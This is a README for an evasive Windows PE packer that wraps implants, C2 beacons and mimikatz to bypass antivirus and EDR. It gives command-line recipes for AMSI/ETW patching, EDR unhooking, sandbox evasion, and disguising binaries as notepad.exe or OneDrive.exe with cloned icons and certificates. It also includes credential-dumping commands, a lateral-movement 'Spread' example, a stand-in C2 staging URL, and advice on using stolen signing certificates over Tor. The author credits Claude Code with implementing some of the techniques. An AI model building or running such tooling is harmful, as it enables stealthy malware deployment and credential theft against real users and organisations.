# PolyEngine — Polymorphic PE Packer 📦

**PolyEngine** is a research-grade, evasive PE packer designed for CTF challenges and low-level Windows security education. It focuses on bypassing EDR and AV heuristics through a layered stack of in-memory execution and obfuscation techniques.

This is a side project I've been working on for some time. I have used Claude Code to implement and correct some of techniques I wanted to implement in my own PE packer. There's a lot of comments on functions and what they do, since it was a big learning experience for me and Claude does this flawlessly (I'm bad at it). I hope it helps some people to learn some Windows internals or with bypassing some AVs and static detections from more advanced solutions when you tackle those ProLabs 🏯. 

🔥 Big thank you to [MalDevAcademy](https://maldevacademy.com/) for all the materials to create it and inspiration.

🌩 Thanks to [vx-underground](https://x.com/vxunderground) for inspiration via some goofy tweet with silly cat.

> **Disclaimer:** This tool is intended exclusively for authorized security testing, CTF competitions and educational use. Usage against systems without explicit permission is prohibited. The author assumes no liability for misuse.

---

## Usage

Build order: **Stub first, then Builder**. Stub Release|x64 emits `stub_v0.bin`..`stub_v19.bin`; Builder embeds one into `.rsrc`.

Ensure `stub_v0.bin`..`stub_v19.bin` are in the working directory (or pass `--stub`).

```
Builder.exe <input> <output> [OPTIONS]

  <input>   Target PE (.exe/.dll) or raw shellcode (.bin)
            Detected in 3 stages: "MZ", valid e_lfanew, sane DOS reserved area.
  <output>  Output executable

Loader:
  --stub <path>              Loader stub PE  [default: random ./stub_v0.bin..stub_v19.bin]
  --preset PRINT|MEDIA|NETWORK|WEB|RANDOM
                             Module stomping DLL preset  [default: PRINT]
  --overload                 Module overloading instead of stomping
                             (NtCreateSection/NtMapViewOfSection, not in PEB LDR)
  --keep-alive               ExitThread(0) instead of ExitProcess
                             (required for C2 implants that spawn their own threads)
  --unhook                   Restore original .text bytes in ntdll/kernel32/
                             kernelbase from \KnownDlls\ clean copies
                             (overwrites EDR inline hooks before any payload syscall)
  --unhook-all               --unhook plus every other KnownDlls-backed module
                             (.rdata/EAT hooks and HW breakpoints still remain) [opt-in]
  --payload-stomp            Run the PE payload from a pool DLL image (MEM_IMAGE)
                             instead of a private RX allocation [opt-in]
  --blockdlls                Enable ProcessSignaturePolicy MicrosoftSignedOnly
                             (blocks unsigned DLL loads; detectable) [opt-in]
  --show-console             Show the CUI payload's console window and rebind
                             stdin/stdout/stderr to it  [default: hidden]
                             (interactive payloads: mimikatz, REPLs, CLIs)

Payload  (PE/DLL only, silently ignored for shellcode):
  --export <name>            DLL export to invoke after DllMain
  --arg <string>             Argument passed to the export  [max 127 chars]

Evasion  (checks ON by default; blockdlls is opt-in):
  --amsi                     Patch AmsiScanBuffer even for native payloads
                             [default: only for .NET assemblies - a native payload
                              gains nothing and the write is a behavioural signature]
  --spoof-name <exe>         Process name for PEB spoof  [default: random from pool]
                             Pool: RuntimeBroker.exe SgrmBroker.exe WmiPrvSE.exe
                                   SearchIndexer.exe taskhostw.exe spoolsv.exe
                                   wlrmdr.exe WMPDMC.exe hvix64.exe
  --exec-ctrl-name <name>    Semaphore name for exec-ctrl check  [default: wuauctl]
                             (max 31 chars)
  --sleep-fwd-ms <ms>        Sleep duration for sleep-fwd check  [default: 500]
                             Detection threshold: 90% of <ms> elapsed
  --uptime-min <minutes>     Uptime threshold for uptime check  [default: 2]
  --hammer-s <seconds>       API-hammer delay duration  [default: 3]
  --disable <token,token...>  Disable one or more features (comma-separated, repeatable)

  OPSEC tokens:
    etw         EtwEventWrite* patches (ETW telemetry suppression)
    amsi        AmsiScanBuffer patch. Fires only when Builder marked the payload
                as AMSI-relevant (a .NET assembly, or --amsi) *and* amsi.dll is
                already mapped in the process - never loads it. A native payload
                skips it: the write is a behavioural signature that buys nothing.
    blockdlls   Keep blockdlls off (default; enable with --blockdlls). The policy
                blocks non-MS-signed DLL loads process-wide.
    spoofing    Call-stack spoofing (SilentMoonwalk RSP pivot)
    peb         PEB path/cmdline spoof
    tls         TLS anti-debug callback. Runtime flag only - the callback records
                detection, EntryPoint kills the process; nothing is patched

  Sandbox/debug check tokens:
    hammer      API-hammer timing delay (VirtualAlloc/Free loop)
    debugger    Debugger detection (PEB flags / NtQueryInformationProcess)
    api-emu     API emulation probe (RtlComputeCrc32 identity check)
    exec-ctrl   Execution-control semaphore (re-execution detection)
    sleep-fwd   Sleep-forwarding detection (timing)
    uptime      System uptime check
    cpu         CPU count check (< 2 logical cores)
    screen      Screen resolution check (<= 1024 px width)
    files       Recent-files count check (< 5 RecentDocs subkeys)
    all         Disable every token listed above

Identity spoofing:
  --pfx <path>               PFX certificate container to sign the output with
  --pfx-pass <password>      PFX passphrase  [omit if PFX has no password]
  --ts-url <url>             RFC 3161 timestamp URL  [default: no timestamping]
                             OPSEC: timestamping reveals build IP/time to the TSA.
                             Enable only when signing from an isolated VM, or when
                             the signature must survive cert revocation.
  --clone-meta <donor.exe>   Clone VERSIONINFO, icon, and Authenticode cert directory
                             from a donor PE (e.g. notepad.exe, OneDrive.exe).
                             Explorer "Details" tab shows donor company/product/version;
                             file icon matches donor; "Digital Signatures" tab shows
                             donor's signer (HashMismatch — defeats visual inspection only).
                             Name output to match donor OriginalFilename field.
                             When combined with --pfx: real signature overwrites cloned cert.
  --uac                      Embed a UAC elevation manifest (requireAdministrator).
                              Output PE prompts for admin privileges on launch.
                              Applied as Phase 10.5 (after packing, before signing).
                              Without --uac every build gets a default asInvoker
                              manifest - a total absence of RT_MANIFEST is itself
                              a static anomaly.

Verify:
  Builder.exe --verify <packed.exe>
                             Validate a packed output without running it: exactly one
                             RT_RCDATA, a PAYLOAD_METADATA block whose magic equals
                             XOR(key_salt), and consistent blobSize/stubSize.
                             Exit 0 = OK, 1 = FAIL <reason>.

Examples:
  Builder.exe implant.exe     packed.exe
  Builder.exe implant.exe     packed.exe --stub stub_v2.bin
  Builder.exe shellcode.bin   packed.exe --keep-alive
  Builder.exe beacon.dll      packed.exe --export Start --keep-alive
  Builder.exe payload.dll     packed.exe --export Execute --arg "calc.exe"
  Builder.exe implant.exe     packed.exe --preset NETWORK --disable etw,tls
  Builder.exe implant.exe     packed.exe --overload --hammer-s 5 --uptime-min 5
  Builder.exe implant.exe     packed.exe --exec-ctrl-name MyMutex --sleep-fwd-ms 1000
  Builder.exe implant.exe     packed.exe --pfx cert.pfx --pfx-pass hunter2
  Builder.exe implant.exe     packed.exe --pfx cert.pfx --ts-url http://timestamp.digicert.com
  Builder.exe implant.exe     notepad.exe --clone-meta C:\Windows\System32\notepad.exe
  Builder.exe implant.exe     notepad.exe --clone-meta notepad.exe --pfx self.pfx
  Builder.exe implant.exe     packed.exe  --uac
  Builder.exe mimikatz.exe    mimi.exe    --show-console --preset WEB --uac --disable uptime,screen,files
  Builder.exe --verify packed.exe
  Builder.exe implant.exe     notepad.exe --uac --clone-meta notepad.exe --pfx self.pfx
```

---

## Examples

Worked examples grouped by scenario. Every flag is opt-out (evasion is fully ON by default), so the simplest invocation already gets the full stack.

<details>
<summary><b>Basic packing - EXE / DLL / shellcode</b></summary>

Pack an unmanaged EXE. Builder detects a PE payload (MZ + valid PE header + sane DOS area) and routes through the RunPE path:
```
Builder.exe implant.exe packed.exe
```

Pack raw position-independent shellcode (Cobalt Strike `.bin`, msfvenom `-f raw`, etc.). No `MZ` → direct call into the decompressed buffer:
```
Builder.exe beacon.bin packed.exe
```

Pack a DLL and call its default `DllMain` only (no export):
```
Builder.exe payload.dll packed.exe
```

Use a stub from a non-default location:
```
Builder.exe implant.exe packed.exe --stub C:\build\release\stub_v1.bin
```

</details>

<details>
<summary><b>DLL payloads with exports - Havoc / Sliver / custom beacons</b></summary>

Call a named export after `DllMain` returns. Most C2 implants ship as a DLL with a single entry export (e.g. Havoc Demon: `Start`, Sliver: `RunSliver`):
```
Builder.exe demon.dll packed.exe --export Start --keep-alive
```

Pass a string argument to the export (max 127 chars). Useful for payloads that take a config string, URL, or shell command:
```
Builder.exe runner.dll packed.exe --export Execute --arg "https://c2.example.com/stage"
Builder.exe loader.dll packed.exe --export Run --arg "C:\\Windows\\System32\\calc.exe"
```

`--keep-alive` is required for any payload that spawns its own threads - without it the loader calls `ExitProcess` and kills the beacon.

</details>

<details>
<summary><b>Long-running implants (C2 beacons)</b></summary>

Cobalt Strike / Sliver / Havoc all spawn a beacon thread and return. The loader thread must terminate without taking the process down:
```
Builder.exe beacon.exe   packed.exe --keep-alive
Builder.exe beacon.bin   packed.exe --keep-alive
Builder.exe demon.dll    packed.exe --export Start --keep-alive
```

</details>

<details>
<summary><b>Module stomping presets - picking a host DLL</b></summary>

The decryptor stub is hidden inside the `.text` section of a benign Windows DLL. Pick the preset whose loaded modules look most legitimate for the target context:
```
Builder.exe implant.exe packed.exe --preset PRINT
Builder.exe implant.exe packed.exe --preset MEDIA
Builder.exe implant.exe packed.exe --preset NETWORK
Builder.exe implant.exe packed.exe --preset WEB
Builder.exe implant.exe packed.exe --preset RANDOM
```

`PRINT` (default) - `xpsservices.dll`, `msi.dll`, `dbghelp.dll`. Common across most workstations.
`NETWORK` - `winhttp.dll`, `wtsapi32.dll`, `wlanapi.dll`. Fits a payload that already needs network APIs loaded.
`WEB` - `mshtml.dll` (idx 10, ~17 MB `.text`) with `msi.dll`/`dbghelp.dll` fallbacks. The largest host in the pool — pick it when a big module fits the process profile better than a small one.
`RANDOM` - three random indices from indices 0-9 (including `bcrypt.dll`); `mshtml.dll` (idx 10) is reachable only via `--preset WEB`.

Payload size no longer constrains the preset. The stomp reserves only the mutated decryptor (~80-150 bytes) inside a `RUNTIME_FUNCTION` of the host, never the blob — Phase 9 compares each host's largest executable section against the decryptor size, so even a 4 MB payload runs on `--preset PRINT`.

Switch from `LoadLibraryW` stomping to `NtCreateSection`+`NtMapViewOfSection` overloading (DLL never enters `PEB.Ldr`):
```
Builder.exe implant.exe packed.exe --overload
Builder.exe implant.exe packed.exe --overload --preset NETWORK
```

</details>

<details>
<summary><b>EDR userland unhooking</b></summary>

Restore clean `.text` bytes for `ntdll`, `kernel32`, `kernelbase` from `\KnownDlls\` over any EDR inline hooks. HellsHall already bypasses sensitive `Nt*` hooks; `--unhook` is needed only when the payload itself calls hooked Win32 APIs (e.g. `LoadLibrary`, `CreateProcess`):
```
Builder.exe implant.exe packed.exe --unhook
Builder.exe implant.exe packed.exe --unhook --preset NETWORK --keep-alive
```

`--unhook-all` extends the pass to every module in PEB LDR that also exists under `\KnownDlls\` (same page-by-page `.text` restore, with timestamp/SizeOfImage/section-layout identity checks). It is opt-in because restoring non-ntdll modules can break unusual hook layouts. It runs in the OPSEC phase **before** module stomping, so at that point the LDR usually contains only `ntdll`/`kernel32`/`kernelbase`; modules loaded later by the payload are not covered. `.rdata`/EAT hooks and hardware breakpoints are not touched by either mode.

</details>

<details>
<summary><b>PEB spoofing - masquerading the process</b></summary>

Override the auto-picked spoof name. Pick something that fits the parent process / launch context (Office macro → `RuntimeBroker.exe` looks weird, `WmiPrvSE.exe` blends in better):
```
Builder.exe implant.exe packed.exe --spoof-name SgrmBroker.exe
Builder.exe implant.exe packed.exe --spoof-name svchost.exe
```

The spoof name is just an ASCII filename - Stub prepends `C:\Windows\System32\` at runtime. Anything not in the default 9-process pool works too.

</details>

<details>
<summary><b>Tuning evasion thresholds</b></summary>

Longer hammer delay against patient sandboxes that run for tens of seconds before judging:
```
Builder.exe implant.exe packed.exe --hammer-s 10
```

Higher uptime threshold - only run if the box has been up for at least 30 minutes (most sandboxes spin a fresh VM per sample):
```
Builder.exe implant.exe packed.exe --uptime-min 30
```

Tighter sleep-forwarding detection (shorter sleep, harder to fast-forward without observable error):
```
Builder.exe implant.exe packed.exe --sleep-fwd-ms 200
```

Custom semaphore name for the exec-control check (avoids clashing with another sample using the default `wuauctl`):
```
Builder.exe implant.exe packed.exe --exec-ctrl-name OneDriveSync
```

Stack everything for a paranoid profile:
```
Builder.exe implant.exe packed.exe --hammer-s 8 --uptime-min 15 --sleep-fwd-ms 250 --exec-ctrl-name TeamsUpdate
```

</details>

<details>
<summary><b>Disabling features for debugging / lab work</b></summary>

When iterating in a debugger, the TLS callback and debugger checks fire immediately. Disable both to attach freely:
```
Builder.exe implant.exe packed.exe --disable tls,debugger
```

Skip every sandbox check (still keeps OPSEC features on - ETW patch, PEB spoof, call-stack spoof):
```
Builder.exe implant.exe packed.exe --disable hammer,debugger,api-emu,exec-ctrl,sleep-fwd,uptime,cpu,screen,files
```

Same thing, shorter:
```
Builder.exe implant.exe packed.exe --disable all
```

Disable specific OPSEC features (e.g. when the target environment doesn't need ETW patching, or PEB spoof breaks a payload that walks its own PEB):
```
Builder.exe implant.exe packed.exe --disable etw
Builder.exe implant.exe packed.exe --disable peb,spoofing
```

`--disable all` ORs **every** token (OPSEC + sandbox/debug checks) and sets the `EVASION_FLAG_NO_ALL` fast-exit shortcut. To keep OPSEC features on while skipping only the checks, list the check tokens explicitly instead of `all`.

</details>

<details>
<summary><b>Interactive payloads — visible console (mimikatz / REPLs)</b></summary>

`RunPE` allocates a console for every CUI payload because its CRT expects one, but keeps it hidden and leaves the std handles inherited from the parent shell in place. `--show-console` does two things: shows the window, and rebinds `stdin`/`stdout`/`stderr` to `CONIN$`/`CONOUT$` of the new console — `AllocConsole` never replaces handles that are already set, so without the rebind an interactive payload keeps writing to the console it was launched from and reads the wrong input buffer.

With `--show-console` the console is created **before** module stomping. The stomp host DLLs (`mshtml`, `msi`, `dbghelp`, …) pull in the legacy `msvcrt.dll`, whose `_ioinit` binds fds 0/1/2 inside its `DllMain` — allocating the console any later leaves them bound to nothing for the rest of the process lifetime. The symptom is a mimikatz window with the right title, an empty screen, a blinking cursor and one core pegged at 100% (`wprintf` writes nothing, `fgetws` returns EOF in a tight loop). Payloads built against ucrt (static CRT) initialise stdio at their own entry point and never show it.

mimikatz is the canonical case: it ships as an EXE (so `--export` is not an option), and its prompt is interactive.

```
Builder.exe mimikatz.exe mimi.exe --show-console --preset WEB --uac --disable uptime,screen,files
mimi.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```

Why exactly these flags:

- `--show-console` — window and rebind are one switch; the window alone would be visible but dead to keyboard input.
- `--preset WEB` — a large, plausible host for a ~1 MB payload. Not a size requirement any more: the stomp only needs room for the decryptor, so `PRINT` works too. Phase 9 prints the per-host verdict against the decryptor size before packing.
- `--uac` — mimikatz needs SeDebugPrivilege for LSASS access; the manifest makes the packed process start elevated.
- `--disable uptime,screen,files` — this is the whole trick. The four sandbox checks are **scored**, and the loader only bails at `score >= 2` (`Evasion_RunChecks`). Disabling three of them leaves `cpu` as the only scorer, so the soft path can never reach the threshold — on any machine, with or without a 1024 px screen, fresh profile or two-minute uptime. Everything else stays armed.

What stays on, and why it is safe for mimikatz:

- `etw`, `amsi`, `spoofing`, `peb`, `tls`, `hammer` — no bearing on the payload's console or its DLLs. In particular the PEB spoof can stay enabled: it rewrites `ImagePathName`/`CommandLine`, which only matters when you pass commands on the command line (see below). Interactively, `argc == 1` is exactly what mimikatz wants, and the process keeps showing up as the spoof name instead of `mimi.exe`.
- `blockdlls` — off by default; if you pass `--blockdlls`, `MicrosoftSignedOnly` only blocks non-Microsoft-signed `LoadLibrary` calls. mimikatz pulls `cryptdll`, `secur32`, `bcrypt`, `ncrypt`, `vaultcli`, `samlib` and friends, all Microsoft-signed, so enabling it is safe for mimikatz. Leave it off if you load a third-party plugin (`mimilib`).
- `debugger`, `api-emu`, `exec-ctrl`, `sleep-fwd` — hard checks, but each one only fires when its condition is genuinely true (debugger attached, emulated API, second concurrent instance, accelerated clock). On a normal box they are free.
- `cpu` — left armed on purpose: it is the one soft check that still costs you nothing after the other three are gone.

What not to reach for:

- `--disable all` - it also kills the ETW/AMSI patches, PEB spoof and call-stack spoofing, buying nothing: the three soft checks above are the only ones that misfire in a lab, and they are already handled. (blockdlls is already off by default.)
- `--export winexec --arg "..."` — two independent reasons it cannot work. `RunPE` invokes the export only inside `if (bIsDll)`, so an EXE payload ignores `--export` silently (Builder does not warn for PE inputs), and `EXPORT_FUNC_T` is `VOID (WINAPI*)(LPCSTR)` while mimikatz's `winexec` takes `wchar_t*` — the command would arrive as a single ANSI byte.
- `--keep-alive` — the payload blocks in its own prompt loop, so `RunPE` never returns and the flag has nothing to keep alive. It matters only for beacons that return from their entry point.

Commands can also be passed on the packed exe's command line; mimikatz parses `argv` exactly as in its own binary:

```
Builder.exe mimikatz.exe mimi.exe --preset WEB --uac --disable peb,uptime,screen,files
mimi.exe "log C:\lab\mimi.log" "privilege::debug" "sekurlsa::logonpasswords" exit
```

This form additionally needs `--disable peb`: `Opsec_SpoofPeb` rewrites both `ImagePathName` and `CommandLine`, so the payload CRT would see `argc == 1` and drop into the interactive prompt instead of running your commands. Without `--show-console` the output lands in a hidden console — write it to a file with mimikatz's own `log` command.

</details>

<details>
<summary><b>Identity cloning — VERSIONINFO, icon, Authenticode cert</b></summary>

Copy the cosmetic identity of any donor PE into the packed output. The output binary's Explorer properties, taskbar icon, and Digital Signatures tab all reflect the donor:

```
Builder.exe implant.exe notepad.exe --clone-meta C:\Windows\System32\notepad.exe
Builder.exe implant.exe OneDrive.exe --clone-meta "C:\Program Files\Microsoft OneDrive\OneDrive.exe"
```

What gets cloned:
- **VERSIONINFO** (`RT_VERSION`) — Explorer "Properties → Details" tab: company, product name, file version, copyright. All language IDs present in the donor are copied.
- **Icon** (`RT_GROUP_ICON` + `RT_ICON`) — the lowest-ID icon group (the one Explorer uses for the shell icon). Taskbar, alt-tab, and file browser all show the donor's icon.
- **Authenticode cert directory** — the raw `WIN_CERTIFICATE` PKCS#7 blob is appended at 8-byte-aligned EOF. Explorer "Properties → Digital Signatures" shows the donor's signer (e.g. `Microsoft Windows`). `Get-AuthenticodeSignature` returns `Status = HashMismatch` — the signature is structurally valid but the hash covers the donor's bytes, not ours. Defeats casual visual inspection; any real verifier (`signtool verify`, `WinVerifyTrust`, AV engines) detects the mismatch.

**OPSEC — OriginalFilename:** the donor's VERSIONINFO embeds `OriginalFilename` (e.g. `notepad.exe`). Some signature checkers and Defender heuristics flag a mismatch between `OriginalFilename` and the actual file name on disk. Name the output to match:
```
Builder.exe implant.exe notepad.exe --clone-meta notepad.exe
```

**Combination with `--pfx`:** when both flags are present, Phase 11 (clone) runs before Phase 12 (sign). The real signature overwrites the cloned cert directory; VERSIONINFO and icon are preserved. `Get-AuthenticodeSignature` shows your certificate as valid, not the donor's hash-mismatched cert:
```
Builder.exe implant.exe notepad.exe --clone-meta notepad.exe --pfx self.pfx --pfx-pass hunter2
```

**Verification:**
```powershell
# Fake cert clone (no --pfx): expect HashMismatch, donor signer
Get-AuthenticodeSignature .\notepad.exe | Format-List *

# Real signature (--pfx): expect Valid, your cert
Get-AuthenticodeSignature .\notepad.exe | Format-List *

# signtool independent check
signtool verify /pa /v notepad.exe
```

</details>

<details>
<summary><b>UAC elevation — requireAdministrator manifest</b></summary>

Embed a `requestedExecutionLevel="requireAdministrator"` manifest so the output PE triggers a UAC prompt on launch and receives a high-integrity token if the user approves:

```
Builder.exe implant.exe packed.exe --uac
```

The manifest is an `RT_MANIFEST` resource (resource ID 1 — `CREATEPROCESS_MANIFEST_RESOURCE_ID`), the same slot the Windows loader checks for application compatibility and privilege manifests. The output is otherwise identical to a build without `--uac`; no changes to the Stub or payload path.

**Combination with `--clone-meta` and `--pfx`:** Phase 10.5 (manifest) runs before Phase 11 (clone) and Phase 12 (sign). The Authenticode signature computed in Phase 12 covers all embedded resources including the manifest — the hash is valid over the final binary. The UAC dialog shows the publisher name from the signing cert:

```
Builder.exe implant.exe notepad.exe --uac --clone-meta notepad.exe --pfx self.pfx --pfx-pass hunter2
```

**OPSEC:** a UAC prompt is a visible, user-facing event. The "Do you want to allow this app to make changes to your device?" dialog displays the on-disk filename and the Authenticode publisher (or "Unknown publisher" if unsigned). Combine `--uac` with `--clone-meta` to show a familiar icon and `--pfx` to show a credible publisher. For unattended execution that already starts from an elevated process (e.g. service, WMI lateral movement, local admin shell), `--uac` is unnecessary.

</details>

<details>
<summary><b>Authenticode signing (PFX, no signtool)</b></summary>

Sign the packed output with a PFX certificate. Builder talks to `mssign32!SignerSignEx2` directly — no `signtool.exe` on the operator workstation, no Windows SDK signing tool required:
```
Builder.exe implant.exe packed.exe --pfx cert.pfx --pfx-pass hunter2
```

PFX with no password (omit the `--pfx-pass` flag entirely):
```
Builder.exe implant.exe packed.exe --pfx cert.pfx
```

Add an RFC 3161 timestamp so the signature stays valid after the cert expires or is revoked. Note that the timestamp authority logs the build IP and the exact signing moment — see the OPSEC note below:
```
Builder.exe implant.exe packed.exe --pfx cert.pfx --pfx-pass hunter2 --ts-url http://timestamp.digicert.com
Builder.exe implant.exe packed.exe --pfx cert.pfx --ts-url http://timestamp.sectigo.com
Builder.exe implant.exe packed.exe --pfx cert.pfx --ts-url http://timestamp.globalsign.com/tsa/r6advanced1
```

**OPSEC — when to skip the timestamp:** `--ts-url` is opt-in. Each request to a public TSA puts the operator's build host into the TSA's HTTP logs alongside the exact second the signature was produced — a strong forensic correlation if the sample later surfaces in incident response. Embedding the timestamp also stamps that same moment into the signature blob inside the packed PE, where any later analyst can read it. When no timestamp is required (typical for self-signed certs or short-lived ops where signature validity beyond cert expiry doesn't matter), omit the flag and signing stays fully air-gappable.

**OPSEC — when to keep the timestamp:** stolen or short-lived code-signing certs that will be revoked benefit from a TSA countersignature — Windows accepts the signature post-revocation as long as the timestamp predates the revocation entry. In that case, sign from an isolated VM through a proxy / Tor, and treat the TSA's logs as a deliberate (but contained) exposure.

The private key is never persisted: `PFXImportCertStore` is called with `PKCS12_NO_PERSIST_KEY`, so no key container appears under `%APPDATA%\Microsoft\Crypto`. SHA-256 digest, CNG-preferred KSP for compatibility with PFXs produced by `New-SelfSignedCertificate` and OpenSSL ≥3.x.

</details>

<details>
<summary><b>Realistic combinations</b></summary>

Cobalt Strike beacon DLL, network-themed host, full evasion, custom mutex name:
```
Builder.exe beacon.dll packed.exe --export Start --keep-alive --preset NETWORK --exec-ctrl-name MicrosoftEdgeUpdate
```

Havoc Demon shellcode, overloading instead of stomping, longer hammer delay:
```
Builder.exe demon.bin packed.exe --keep-alive --overload --hammer-s 6
```

Stage-2 EXE for a CTF where you control the trigger and don't need anti-debug:
```
Builder.exe stage2.exe packed.exe --disable all --disable tls,debugger
```

Lateral-movement helper DLL with a path argument:
```
Builder.exe lateral.dll packed.exe --export Spread --arg "\\\\TARGET\\C$\\Users\\Public\\" --keep-alive --unhook
```

Long-term implant disguised as a common Microsoft binary, full evasion stack:
```
Builder.exe beacon.exe OneDrive.exe --clone-meta "C:\Program Files\Microsoft OneDrive\OneDrive.exe" --keep-alive --preset NETWORK --uptime-min 10
```

Packed sample with a real self-signed cert + matching VERSIONINFO identity:
```
Builder.exe implant.exe notepad.exe --clone-meta notepad.exe --pfx lab.pfx --pfx-pass test
```

</details>

---

## Build

**Visual Studio 2022 (MSVC v143), Release|x64 only.** Open `PolyEngine.sln`.

Build order matters:
1. **Stub** project (Release|x64) → MSBuild fan-out emits `x64/Release/stub_v0.bin` … `stub_v19.bin` (`POLY_VARIANT=0..3` × a per-binary `/ORDER` function permutation)
2. **Builder** project → produces `x64/Release/Builder.exe` (shared solution OutDir; `Builder/x64/Release/` holds intermediates only)

Each `stub_v*.bin` is a PE with linker entry `EntryPoint` only (no CRT). Variants differ in OPSEC phase order, `POLY_SEED` code paths, HellsHall instruction shapes, StackSpoof scan/selection and decoy/island layout; the `g_Spoof*` data layout and ABI stay fixed. Builder picks one at random from the CWD (or via `--stub`), runs StubMorph, then embeds the payload under a per-build RT_RCDATA ID.

MASM: `Stub.vcxproj` → `HellsHall.asm`; Builder → `Engine/DecryptorStub.asm`. No CMake, no Makefile.

The solution also builds **PolyEngine.GUI** (native Win32 + OpenGL3 + Dear ImGui, vendored in-tree) and its test runner. Both land in `x64/Release/` next to `Builder.exe` and `stub_v*.bin` — the GUI resolves Builder/stub paths from its own directory, so it works straight after the build with zero configuration. Run `x64/Release/PolyEngine.GUI.exe`; run `x64/Release/PolyEngine.GUI.Tests.exe` to execute the unit tests (38 tests, no external framework). GUI projects are x64-only and are skipped in Release|x86 solution builds.

**Functional tests:** `tests/run_all.ps1` runs the whole suite in order. Individually: `tests/build_payloads.ps1` once, then `tests/run_matrix.ps1` (EXE/GUI/DLL/shellcode; default `-Variants 0,6,9,16` covers every `POLY_SEED` axis), `tests/verify_stub_variants.ps1` (every stub, `--overload`) and `tests/stub_text_hashes.ps1` (distinct `.text` hashes). Feature-specific: `tests/payload_stomp_test.ps1` (MEM_PRIVATE → MEM_IMAGE), `tests/peb_spoof_test.ps1` (LDR names) and `tests/blockdlls_test.ps1` (MicrosoftSignedOnly bit). Do not run matrix/verify concurrently — they share the payloads' fixed `%TEMP%\polyengine_tests` marker directory.

![GUI-1](images/gui_1.png)

![GUI-2](images/gui_2.png)

![GUI-3](images/gui_3.png)

**To add a new API hash:** compute `Djb2HashA("ApiName")` (same algorithm as in `ApiHashing.cpp`), add a `g_Hash_*` global in `ApiHashing.h`, initialize it in `ApiHashing_InitHashes()`.

---

## Architecture Overview

Three components implementing a **pack → encrypt → inject** pipeline: **Builder** packs the input PE/shellcode, **Engine** (shared lib) provides crypto/compression/mutation primitives, **Stub** is the runtime executor embedded in the output PE.

<details>
<summary>Detailed pipeline + Stub execution flow</summary>

```
Builder.exe
  ├── picks loader stub (random stub_v*.bin, or --stub <path>)
  ├── reads target PE or raw shellcode (.bin)
  ├── LZNT1 compress
  ├── CompoundEncrypt (inner cipher: XOR+ROL+ADD+XOR, per-build key)
  ├── MutationEngine → unique polymorphic ASM decryptor per build
  ├── CryptGenRandom → per-build XTEA key salt + DLL preset indices
  ├── XTEA-CTR encrypt (outer layer)
  ├── EntropyEncode (Phase 8.5) — nibble→text shaping, 2x size, ~4.58 bits/byte
  ├── BuildInfectedPE:
  │     ├── StubMorph_Apply → timestamp, section profile, linker version, Rich synth/strip, island/tag randomize
  │     ├── write stub → output PE
  │     └── UpdateResource(RT_RCDATA, random id) → [encoded blob (blobSize*2) | 280-byte metadata]
  ├── manifest (always: asInvoker or requireAdministrator with --uac)
  ├── (optional) clone-meta
  ├── DecoyImports (Phase 11.5) — synthetic .idata, benign kernel32 imports
  ├── (optional) Authenticode sign
  ├── final PE checksum write (always)
  └── Output.exe

Output.exe (= stub_v* variant + StubMorph + .rsrc payload)
  ├── Loader_InitApis          — ApiHashing_InitHashes + resolve kernel32 APIs
  ├── Loader_LoadPayload       — GetPayloadFromResource (EntropyDecode + 280-byte metadata / opsecFlags)
  ├── Loader_BlockDlls         - SetProcessMitigationPolicy(SignaturePolicy, MS-only; only with --blockdlls)
  ├── Loader_Evasion           — HammerDelay + RunChecks (Win32 only, before syscalls)
  ├── Loader_InitSyscalls      — FreshyCalls SSN sort + InitNtApi (HellsHall bind)
  ├── Loader_OpsecPhase        — order depends on POLY_VARIANT (0..3):
  │     Unhook / StackSpoof_Init / PatchEtw / PatchAmsi / XTEA decrypt / SpoofPeb
  │     (g_Spoof* layout/ABI identical; HellsHall code shapes vary with POLY_SEED)
  ├── Loader_DecryptExec       — ModuleStomp or ModuleOverload; decryptor RX call (RCX=payload);
  │                               LZNT1 decompress; restore stomped .text
  └── Loader_RunPayload        — StackSpoof_Cleanup then RunPE (PE) or RX+call (shellcode);
                                  keep-alive: ExitThread (PE) or Sleep park (raw SC)
```

</details>

---

## Evasion Techniques

<details>
<summary><b>Loader variants — <code>stub_v0.bin</code>..<code>stub_v19.bin</code></b></summary>

Stub Release|x64 builds **20** loaders via MSBuild, on two independent axes. `POLY_VARIANT = i % 4` picks the OPSEC phase order; a `BeforeTargets="Link"` step (`Stub/gen_order_file.ps1`) shuffles the stub's own C-linkage functions and feeds `link /ORDER:@file`, so each binary also has a different code layout. Measured: **20/20 distinct `.text` hashes**, adjacent variants differ in ~96 % of code-section bytes. Per-variant decoy/island sizes (`PolyIslands.c`) diverge as before. `POLY_SEED` (0..19) also selects semantically equivalent instruction shapes in `HellsHall.asm` and different gadget-scan/config-selection paths in `StackSpoof.c`; the ABI, synthetic-stack layout and `g_Spoof*` data layout stay fixed. Measured: `HellsHall.obj` and `StackSpoof.obj` disassembly are distinct across all 20 seeds. A YARA rule on the semantic core can still match — this raises the cost, it is not full immunity.

Each inner build also receives `POLY_SEED=0..19`. In addition to `/ORDER`, four independent code-path axes diversify the loader: PEB LDR walk direction, SSN sort (insertion vs selection), preset-DLL iteration order and DLL-resolver order. HellsHall instruction shapes and StackSpoof scan/selection paths also vary with the seed; the ABI and `g_Spoof*` layout stay fixed. A YARA rule on the semantic core (dispatch/wrinkle chain) can still match — this is anti-hash/anti-body diversity, not full polymorphism.

| Variant | `Loader_OpsecPhase` order |
|---|---|
| V0 | Unhook → Spoof → ETW → AMSI → XTEA → PEB |
| V1 | Spoof → Unhook → XTEA → PEB → ETW → AMSI |
| V2 | Unhook → Spoof → PEB → XTEA → ETW → AMSI |
| V3 | Spoof → Unhook → ETW → AMSI → XTEA → PEB |

Builder with no `--stub` picks randomly among `stub_v*.bin` in the CWD (`CryptGenRandom`). `--stub <path>` forces one file.

Cost: ~26 s on 16 cores, ~130 s single-threaded. `tests/stub_text_hashes.ps1` still proves **20/20 distinct binaries**, but after `POLY_SEED` it no longer isolates `/ORDER`: seeds differ even with `/ORDER` inert. A `/Gy`-off regression would need a COMDAT/order-file check of its own — the hash count alone would not catch it.

</details>

<details>
<summary><b>Pack-time StubMorph</b></summary>

Before writing the output PE, `StubMorph_Apply` (`Engine/StubMorph.c`) mutates the chosen loader image in-place:

- plausible `TimeDateStamp` drawn from **[now−5y, now]** — a fully random DWORD can land in the future, which is a heuristic flag
- toolchain-profile section names (MSVC / MinGW / Delphi / NSIS style, picked per build; skips `.rsrc`, `.reloc`, `.tls`, `.CRT`) — random 8-char names would trip UPX-style packer heuristics
